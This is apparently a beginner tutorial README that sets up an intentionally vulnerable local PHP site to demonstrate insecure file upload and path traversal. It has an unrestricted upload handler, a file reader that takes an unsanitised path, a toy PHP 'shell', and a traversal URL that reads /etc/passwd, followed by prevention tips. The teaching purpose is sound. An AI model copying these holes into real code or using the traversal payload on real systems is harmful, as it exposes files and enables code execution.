# 🔥 Insecure File Upload + Path Traversal

A completely beginner-friendly, local-only demonstration showing how Insecure File Upload + Path Traversal vulnerabilities combine to create Remote Code Execution (RCE).

## ⚖️ Legal Disclaimer
**For educational purposes only.** This code is intentionally vulnerable. Do not run this on a public server or expose it to the internet. Unauthorized testing on systems you do not own is illegal.

## 🚀 Part 1 — Setup Vulnerable Demo Website

### 1️⃣ Create Project Folder
```bash
mkdir uploadDemo
cd uploadDemo
```

### 2️⃣ Create upload.php
```php
<?php
if(isset($_FILES['file'])){
    $file = $_FILES['file']['name'];
    $tmp = $_FILES['file']['tmp_name'];
    move_uploaded_file($tmp, "uploads/" . $file);
    echo "File uploaded: " . $file;
    echo "<br><a href='uploads/$file'>Open File</a>";
}
?>
<!doctype html>
<html>
<body>
<h2>Upload Any File</h2>
<form method="POST" enctype="multipart/form-data">
  <input type="file" name="file"><br><br>
  <button type="submit">Upload</button>
</form>
</body>
</html>
```

### Create uploads folder
```bash
mkdir uploads
```

### Run PHP server
```bash
php -S 0.0.0.0:8082
```

Visit http://localhost:8082/upload.php

## 🧪 Part 2 — Insecure File Upload Demo

### Create shell.php
```php
<?php echo "Hacked! PHP Shell Running"; ?>
```

Upload `shell.php` → open it → code executes.

## 🧭 Part 3 — Path Traversal Demo

### Create read.php
```php
<?php
$file = $_GET['file'];
echo "<pre>";
echo file_get_contents($file);
echo "</pre>";
```

Test:
- http://localhost:8082/read.php?file=upload.php
- http://localhost:8082/read.php?file=uploads/shell.php

## 💀 Part 4 — Combine Both → RCE

### Final payloads:
#### We can use read.php to break out of the web directory and read sensitive Linux files.
```bash
http://localhost:8082/read.php?file=../../../../../../../../etc/passwd
```
#### Read your uploaded shell using the traversal tool:
```bash
http://localhost:8082/read.php?file=uploads/shell.php
```

## 🛡️ Prevention:
- Allow safe extensions only  
- Server-side validation  
- Block executable files  
- Rename uploaded files  
- Store uploads outside webroot  
- Sanitize paths  
- Block ../ traversal  
- Antivirus scanning  

## 👨‍💻 Author:
Made with ❤️ by The Techzeen
